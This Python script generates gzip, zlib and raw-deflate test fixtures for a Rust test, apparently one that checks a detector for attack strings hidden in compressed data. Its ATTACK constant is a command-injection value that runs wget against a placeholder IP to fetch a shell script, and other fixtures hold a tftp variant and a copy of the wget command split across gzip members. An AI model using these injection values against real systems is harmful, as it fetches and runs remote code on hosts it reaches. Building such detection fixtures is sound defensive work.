"""Writes the samples for tests/packed.rs with zlib: make.py"""
import gzip, random, zlib
from pathlib import Path

HERE = Path(__file__).parent
random.seed(4)
words = ["status", "router", "value", "temperature", "2026-12-24", "ok", "failed", "\n", "device", "0.25"]
text = lambda n: " ".join(random.choice(words) for _ in range(n)).encode()
ATTACK = b"&cmd=;wget http://198.51.100.9/a.sh;"


def raw(data: bytes, level: int = 9, strategy: int = 0) -> bytes:
    c = zlib.compressobj(level, zlib.DEFLATED, -15, 9, strategy)
    return c.compress(data) + c.flush()


def save(name: str, packed: bytes, plain: bytes) -> None:
    (HERE / f"{name}.packed").write_bytes(packed)
    (HERE / f"{name}.plain").write_bytes(plain)


random.seed(4)
for name, plain, pack in (
    ("gzip_attack", text(300) + ATTACK + text(50), lambda d: gzip.compress(d, 9, mtime=0)),
    ("gzip_coded_attack", b"a=1&cmd=tftp+192.0.2.1", lambda d: gzip.compress(d, 9, mtime=0)),
    ("zlib_fixed_attack", ATTACK, lambda d: zlib.compress(d, 9)),
    ("raw_attack", text(40) + ATTACK, raw),
    ("raw_huffman_attack", text(200) + ATTACK, lambda d: raw(d, 9, zlib.Z_HUFFMAN_ONLY)),
    ("stored_attack", text(20) + ATTACK, lambda d: zlib.compress(d, 0)),
    ("random_harmless", random.randbytes(3000), lambda d: gzip.compress(d, 9, mtime=0)),
    ("far_harmless", random.randbytes(500) + bytes(32000) + random.randbytes(500), lambda d: zlib.compress(d + d[:500], 9)),
    ("empty_harmless", b"", lambda d: gzip.compress(d, 9, mtime=0)),
):
    save(name, pack(plain), plain + plain[:500] if name == "far_harmless" else plain)
half = text(30) + b" wg"
full = b"\x1f\x8b\x08\x1f" + bytes(6) + b"\x04\0abcd" + b"name\0" + b"comment\0" + b"\0\0"
save("two_parts_attack", full + raw(half) + zlib.crc32(half).to_bytes(4, "little") + len(half).to_bytes(4, "little")
     + gzip.compress(b"et http://198.51.100.9/ ", 9, mtime=0), half + b"et http://198.51.100.9/ ")
(HERE / "zeros.only").write_bytes(gzip.compress(bytes(1 << 20), 9, mtime=0))
